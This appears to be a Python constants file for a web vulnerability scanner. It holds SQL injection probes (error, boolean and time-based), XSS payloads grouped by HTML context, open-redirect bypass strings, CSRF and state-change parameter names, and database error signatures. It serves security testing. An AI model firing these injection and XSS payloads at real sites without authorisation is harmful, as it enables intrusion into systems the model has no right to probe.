SQL_ERROR_SIGNATURES = [
    ("MySQL", r"SQL syntax.*MySQL|Warning.*mysql_|MySqlException|check the manual that corresponds to your MySQL"),
    ("MSSQL", r"Microsoft OLE DB Provider for SQL Server|Unclosed quotation mark after the character string|Incorrect syntax near|System\.Data\.SqlClient\.SqlException"),
    ("PostgreSQL", r"PostgreSQL.*ERROR|Warning.*\Wpg_|unterminated quoted string at or near|invalid input syntax for"),
    ("Oracle", r"ORA-\d{4,5}|Oracle error|quoted string not properly terminated"),
    ("SQLite", r"SQLite/JDBCDriver|SQLite\.Exception|sqlite3\.OperationalError|unrecognized token"),
    ("Generic", r"SQLSTATE\[|ODBC SQL Server Driver|syntax error at or near|You have an error in your SQL syntax"),
]

ERROR_PAYLOADS = [
    "'",
    '"',
    "')",
    '")',
    "';",
    '";',
    "\\",
    "'||'",
    "' OR '1'='1",
    "1'",
    '1"',
    "1')",
    "1))",
    "admin'--",
    "%27",
]

BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    ('" AND "1"="1', '" AND "1"="2'),
    ("1 AND 1=1", "1 AND 1=2"),
    ("1) AND (1=1", "1) AND (1=2"),
    ("' AND 'a'='a", "' AND 'a'='b"),
    ("1 AND '1'='1", "1 AND '1'='2"),
]

TIME_PAYLOADS = [
    ("MySQL", "' AND SLEEP({s})-- -", "' AND SLEEP(0)-- -"),
    ("MySQL", "1 AND SLEEP({s})", "1 AND SLEEP(0)"),
    ("MySQL", "' OR SLEEP({s})-- -", "' OR SLEEP(0)-- -"),
    ("PostgreSQL", "';SELECT pg_sleep({s})-- -", "';SELECT pg_sleep(0)-- -"),
    ("PostgreSQL", "1;SELECT pg_sleep({s})", "1;SELECT pg_sleep(0)"),
    ("MSSQL", "';WAITFOR DELAY '0:0:{s}'-- -", "';WAITFOR DELAY '0:0:0'-- -"),
    ("Oracle", "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',{s})-- -", "' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',0)-- -"),
]

XSS_PAYLOADS = {
    "html": [
        "<svg/onload=alert('{t}')>",
        "<img src=x onerror=alert('{t}')>",
        "<script>alert('{t}')</script>",
        "<details open ontoggle=alert('{t}')>",
        "<body onload=alert('{t}')>",
    ],
    "attribute": [
        "\"><svg/onload=alert('{t}')>",
        "'><svg/onload=alert('{t}')>",
        "\" onmouseover=alert('{t}') x=\"",
        "' onmouseover=alert('{t}') x='",
        "\" autofocus onfocus=alert('{t}') x=\"",
        "`><svg/onload=alert('{t}')>",
    ],
    "script": [
        "</script><svg/onload=alert('{t}')>",
        "';alert('{t}');//",
        "\";alert('{t}');//",
        "</script><img src=x onerror=alert('{t}')>",
    ],
    "tag": [
        "><svg/onload=alert('{t}')>",
        " onmouseover=alert('{t}') x=",
        "><img src=x onerror=alert('{t}')>",
    ],
    "url": [
        "javascript:alert('{t}')",
        "javascript:alert('{t}')//",
        "data:text/html,<svg/onload=alert('{t}')>",
        "javascript:alert('{t}')?x=",
    ],
}

REDIRECT_PARAM_NAMES = [
    "url", "uri", "next", "redirect", "redirect_url", "redirect_uri", "return", "returnurl",
    "return_url", "dest", "destination", "continue", "target", "redir", "goto", "out",
    "link", "r", "u", "to", "forward", "callback", "checkout_url", "success_url", "back",
    "backurl", "back_url", "image_url", "domain", "site",
]

REDIRECT_PAYLOADS = [
    "https://www.example.com/",
    "//www.example.com/",
    "///www.example.com/",
    "////www.example.com/",
    "/\\www.example.com/",
    "\\/www.example.com/",
    "https:www.example.com/",
    "https:/www.example.com/",
    "https://www.example.com@www.example.com/",
    "https%3A%2F%2Fwww.example.com%2F",
    "%2F%2Fwww.example.com%2F",
    "https://www.example.com%2F%2E%2E",
]

TOKEN_NAME_PATTERN = (
    "csrf", "xsrf", "token", "authenticity", "nonce", "__requestverification", "antiforgery", "requestverification",
)

STATE_PARAM_NAMES = ["action", "do", "cmd", "op", "delete", "remove", "edit", "update", "logout", "signout", "buy", "transfer"]

RISKY_FORM_WORDS = ["delete", "remove", "destroy", "logout", "signout", "unsubscribe", "cancel", "transfer", "buy", "checkout"]

SECURITY_HEADERS = [
    "content-security-policy",
    "strict-transport-security",
    "x-frame-options",
    "x-content-type-options",
    "referrer-policy",
    "permissions-policy",
    "cross-origin-opener-policy",
    "cross-origin-resource-policy",
]
